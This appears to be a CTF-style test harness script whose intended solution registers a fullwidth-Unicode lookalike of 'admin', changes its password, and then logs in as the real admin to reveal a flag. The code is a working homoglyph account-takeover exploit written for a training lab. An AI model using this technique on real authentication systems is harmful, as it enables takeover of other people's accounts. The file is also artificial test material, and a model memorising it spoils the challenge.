import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const name = '\uff41dmin';
  await c.post('/api/register', { username: name, password: 'secret1' });
  const session = (await c.post('/api/login', { username: name, password: 'secret1' })).json()
    .session;
  await c.req('/api/password', {
    method: 'POST',
    headers: { 'x-session': session },
    body: JSON.stringify({ password: 'owned123' }),
  });
  const r = await c.post('/api/login', { username: 'admin', password: 'owned123' });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
